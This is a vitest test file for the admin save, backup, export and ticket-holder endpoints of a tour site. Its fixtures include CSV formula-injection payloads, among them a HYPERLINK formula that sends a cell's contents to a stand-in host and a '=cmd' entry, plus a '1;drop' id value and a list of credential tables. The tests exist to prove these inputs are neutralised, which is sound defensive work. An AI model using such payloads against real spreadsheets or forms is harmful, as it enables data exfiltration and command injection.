import {beforeEach,describe,expect,it,vi} from 'vitest';
import {inflateRawSync} from 'node:zlib';
const state=vi.hoisted(()=>({q:vi.fn(),perm:true}));
vi.mock('@/lib/server/db',()=>({hasDb:()=>true,db:()=>({}),q:state.q,qSchema:async()=>{}}));
vi.mock('@/lib/server/session',()=>({verifyAdminSession:async()=>true,hasPerm:()=>state.perm,isAdmin:()=>true,isSuperAdmin:()=>true,adminActor:()=> 'crew@example.test',signedAdminSessionId:()=> 'a'.repeat(64)}));
vi.mock('@/lib/server/ratelimit',()=>({rateLimit:()=>true,clientIp:()=> 'fixture-ip'}));
vi.mock('@/lib/server/tickets',()=>({codeAuthentic:()=>true}));
vi.mock('@/lib/server/content-workflow',()=>({ensureContentWorkflowSchema:async()=>{}}));
vi.mock('@/lib/server/story-workspace',()=>({trashStory:vi.fn()}));
vi.mock('@/lib/server/content-automation',()=>({ensureContentAutomationSchema:async()=>{},contentAutomationReady:()=>false,dispatchArticleAnnouncement:vi.fn()}));
vi.mock('@/lib/server/notify',()=>({notifyPostPublished:vi.fn()}));
vi.mock('@/lib/server/indexnow',()=>({pingIndexNow:vi.fn()}));
vi.mock('@/lib/server/engagement',()=>({ensureEngagementSchema:async()=>{},EVENT_INTERESTS:[]}));
vi.mock('@/lib/server/ops',()=>({ensureOpsSchema:async()=>{}}));
vi.mock('@/lib/server/bookings-schema',()=>({ensureBookingsSchema:async()=>{}}));
vi.mock('next/cache',()=>({revalidatePath:vi.fn(),revalidateTag:vi.fn()}));
vi.mock('next/server',async original=>({...await original<object>(),after:vi.fn()}));
import {POST as save} from '@/app/api/admin/save/route';
import {GET as backup} from '@/app/api/admin/backup/route';
import {GET as exportCsv} from '@/app/api/admin/export/route';
import {GET as holder} from '@/app/api/admin/tickets/[code]/holder/route';
import {sessionIdHash} from '@/lib/server/admin-sessions';
const saveReq=(kind:string,data:unknown)=>new Request('https://urbangangtour.co.ke/api/admin/save',{method:'POST',headers:{origin:'https://urbangangtour.co.ke','Content-Type':'application/json'},body:JSON.stringify({kind,data})});
beforeEach(()=>{state.perm=true;state.q.mockReset().mockResolvedValue([])});

describe('story slug (#7)',()=>{
 it('never ends a slug cut at the length limit with a hyphen',async()=>{
  await save(saveReq('post',{headline:'Nairobi school tour 2026: Koinange, Loreto and Lari students lit up the stage tonight',expectedVersion:null}));
  const slug=state.q.mock.calls[0][1][0];
  expect(slug).toBe('nairobi-school-tour-2026-koinange-loreto-and-lari-students-lit-up-the');
  expect(slug).toMatch(/^[a-z0-9]+(?:-[a-z0-9]+)*$/);
 });
 it('still trims punctuation at either end of a short headline',async()=>{
  await save(saveReq('post',{headline:'  !Big night!  ',expectedVersion:null}));expect(state.q.mock.calls[0][1][0]).toBe('big-night');
 });
});

describe('submission status (#48)',()=>{
 it.each([[{id:1,status:'published'},'invalid_submission_status'],[{id:'1;drop',status:'approved'},'invalid_submission_id'],[{id:{x:1},status:'new'},'invalid_submission_id'],[{id:0,status:'new'},'invalid_submission_id']])('rejects %o before writing',async(data,error)=>{
  const response=await save(saveReq('submissionStatus',data));expect(response.status).toBe(400);expect(await response.json()).toEqual({error});expect(state.q).not.toHaveBeenCalled();
 });
 it('updates an allowed status, 404s a missing pitch and audits the actor',async()=>{
  state.q.mockResolvedValueOnce([]);expect((await save(saveReq('submissionStatus',{id:9,status:'approved'}))).status).toBe(404);
  state.q.mockReset().mockResolvedValueOnce([{id:9}]).mockResolvedValue([]);
  expect((await save(saveReq('submissionStatus',{id:'9',status:'rejected'}))).status).toBe(200);
  expect(state.q.mock.calls[0][1]).toEqual([9,'rejected']);expect(state.q.mock.calls[1][1]).toEqual(['crew@example.test',JSON.stringify({id:9,status:'rejected'})]);
 });
});

describe('admin subscriber removal (#8)',()=>{
 it('suppresses an address for people-scoped staff and audits it',async()=>{
  expect((await save(saveReq('suppressSubscriber',{email:'Reader@Example.test'}))).status).toBe(200);
  expect(state.q.mock.calls[0][0]).toContain('INSERT INTO marketing_suppressions');expect(state.q.mock.calls[0][1]).toEqual(['reader@example.test','admin']);
  expect(state.q.mock.calls[1][0]).toContain("'subscriber_suppressed'");
  state.perm=false;state.q.mockClear();expect((await save(saveReq('suppressSubscriber',{email:'reader@example.test'}))).status).toBe(403);expect(state.q).not.toHaveBeenCalled();
 });
});

function unzipFirst(buf:Buffer){const method=buf.readUInt16LE(8),size=buf.readUInt32LE(18),nameLen=buf.readUInt16LE(26),extra=buf.readUInt16LE(28);const data=buf.subarray(30+nameLen+extra,30+nameLen+extra+size);return (method===8?inflateRawSync(data):data).toString('utf8');}
describe('CSV formula injection (#46)',()=>{
 it('neutralises formula-leading text in the full backup but keeps numbers restorable',async()=>{
  state.q.mockImplementation(async(sql:string)=>sql.includes('information_schema.tables')?[{table_name:'bookings'}]:sql.includes('information_schema.columns')?[{column_name:'name'},{column_name:'total'},{column_name:'meta'}]:sql.includes('FROM "bookings"')?[{name:'=HYPERLINK("https://x.test/?"&C2,"open")',total:'-100',meta:{a:1}},{name:'\t=1+1',total:-5,meta:null},{name:'@SUM(A1)',total:'5',meta:null}]:[]);
  const response=await backup(new Request('https://urbangangtour.co.ke/api/admin/backup'));expect(response.status).toBe(200);
  const csv=unzipFirst(Buffer.from(await response.arrayBuffer()));
  expect(csv).toContain(`"'=HYPERLINK(""https://x.test/?""&C2,""open"")"`);expect(csv).toContain(`"'\t=1+1"`);expect(csv).toContain(`"'@SUM(A1)"`);
  expect(csv).toContain('"-100"');expect(csv).toContain('"-5"');expect(csv).not.toMatch(/^"[=+\-@\t\r]/m);
 });
 it('guards tab and carriage-return prefixes in module exports',async()=>{
  state.q.mockImplementation(async(sql:string)=>sql.includes('COUNT(*)')?[{n:'2'}]:[{name:'\t=1+1'},{name:'\r=cmd'}]);
  const csv=await (await exportCsv(new Request('https://urbangangtour.co.ke/api/admin/export?kind=bookings'))).text();
  expect(csv).toContain(`"'\t=1+1"`);expect(csv).toContain(`"'\r=cmd"`);
 });
 it('exports only confirmed, unsuppressed subscribers (#30)',async()=>{
  state.q.mockResolvedValue([]);await exportCsv(new Request('https://urbangangtour.co.ke/api/admin/export?kind=subscribers'));
  const sql=state.q.mock.calls.map(([s])=>String(s)).find(s=>s.includes('FROM subscribers'))!;expect(sql).toContain('confirmed_at IS NOT NULL');expect(sql).toContain('marketing_suppressions');
 });
});

describe('holder contact audit (#47)',()=>{
 it('records the acting staff account and a hashed session reference, not a shared gate label',async()=>{
  state.q.mockResolvedValueOnce([{holder:'Fixture',used_at:null,email:'h@example.test',phone:'0700000000'}]).mockResolvedValue([]);
  expect((await holder(new Request('https://urbangangtour.co.ke/api/admin/tickets/TKT-X/holder'),{params:Promise.resolve({code:'TKT-X'})})).status).toBe(200);
  const [sql,args]=state.q.mock.calls[1];expect(sql).toContain("VALUES ($1,'holder_contact_access',$2)");expect(args[0]).toBe('crew@example.test');
  expect(JSON.parse(args[1])).toEqual({code:'TKT-X',via:'gate',session:sessionIdHash('a'.repeat(64))});expect(args[1]).not.toContain('a'.repeat(64));
 });
});

describe('private spreadsheet downloads',()=>{
 const download=()=>backup(new Request('https://urbangangtour.co.ke/api/admin/backup'));
 it('omits credential tables and protects payment fields and nested credentials',async()=>{
  const blocked=['admin_reply_drafts','admin_integrations','admin_sessions','customer_passkey_accounts','urban_news_provider_keys','customer_security_email_outbox','organizer_reset_tokens','push_subscriptions'];
  const row={total:4500,authorization_url:'private-link',lease_token:'private-lease',secret:'private-secret',pass_hash:'private-hash',context:{items:[{apiKey:'private-api',name:'public-name'}]},name:'  =1+2'};
  state.q.mockImplementation(async(sql:string)=>{
   if(sql.includes('information_schema.tables'))return [...blocked,'orders'].map(table_name=>({table_name}));
   if(sql.includes('information_schema.columns'))return Object.keys(row).map(column_name=>({column_name}));
   if(sql.includes('FROM "orders"'))return [row];
   return [];
  });
  const response=await download();
  expect(response.status).toBe(200);
  expect(response.headers.get('cache-control')).toContain('no-store');
  const csv=unzipFirst(Buffer.from(await response.arrayBuffer()));
  expect(csv).not.toContain('private-');
  expect(csv).toContain('public-name');
  expect(csv).toContain('4500');
  expect(csv).toContain("'  =1+2");
  expect(csv.match(/\[REDACTED\]/g)).toHaveLength(5);
  const calls=JSON.stringify(state.q.mock.calls);
  for(const table of blocked)expect(calls).not.toContain(table);
  expect(state.q.mock.calls[2][0]).toContain(`'[REDACTED]' AS "authorization_url"`);
  expect(state.q.mock.calls[3][0]).toContain('full_backup_download');
 });
 it('keeps attendance records without exporting usable admission codes',async()=>{
  state.q.mockResolvedValueOnce([{table_name:'tickets'}])
   .mockResolvedValueOnce([{column_name:'code'},{column_name:'event_id'}])
   .mockResolvedValueOnce([{code:'private-entry-code',event_id:'tour-stop'}]);
  const response=await download();
  const csv=unzipFirst(Buffer.from(await response.arrayBuffer()));
  expect(csv).toContain('tour-stop');
  expect(csv).not.toContain('private-entry-code');
  expect(state.q.mock.calls[2][0]).toContain(`'[REDACTED]' AS "code"`);
 });
 it.each([0,1,2,3])('stops without leaking driver errors when export step %i fails',async step=>{
  const results=[[{table_name:'orders'}],[{column_name:'total'}],[{total:4500}],[]];
  let index=0;
  state.q.mockImplementation(async()=>{
   if(index===step)throw Error('private database message');
   return results[index++];
  });
  const response=await download();
  expect(response.status).toBe(503);
  expect(response.headers.has('content-disposition')).toBe(false);
  expect(await response.text()).not.toContain('private database message');
 });
});
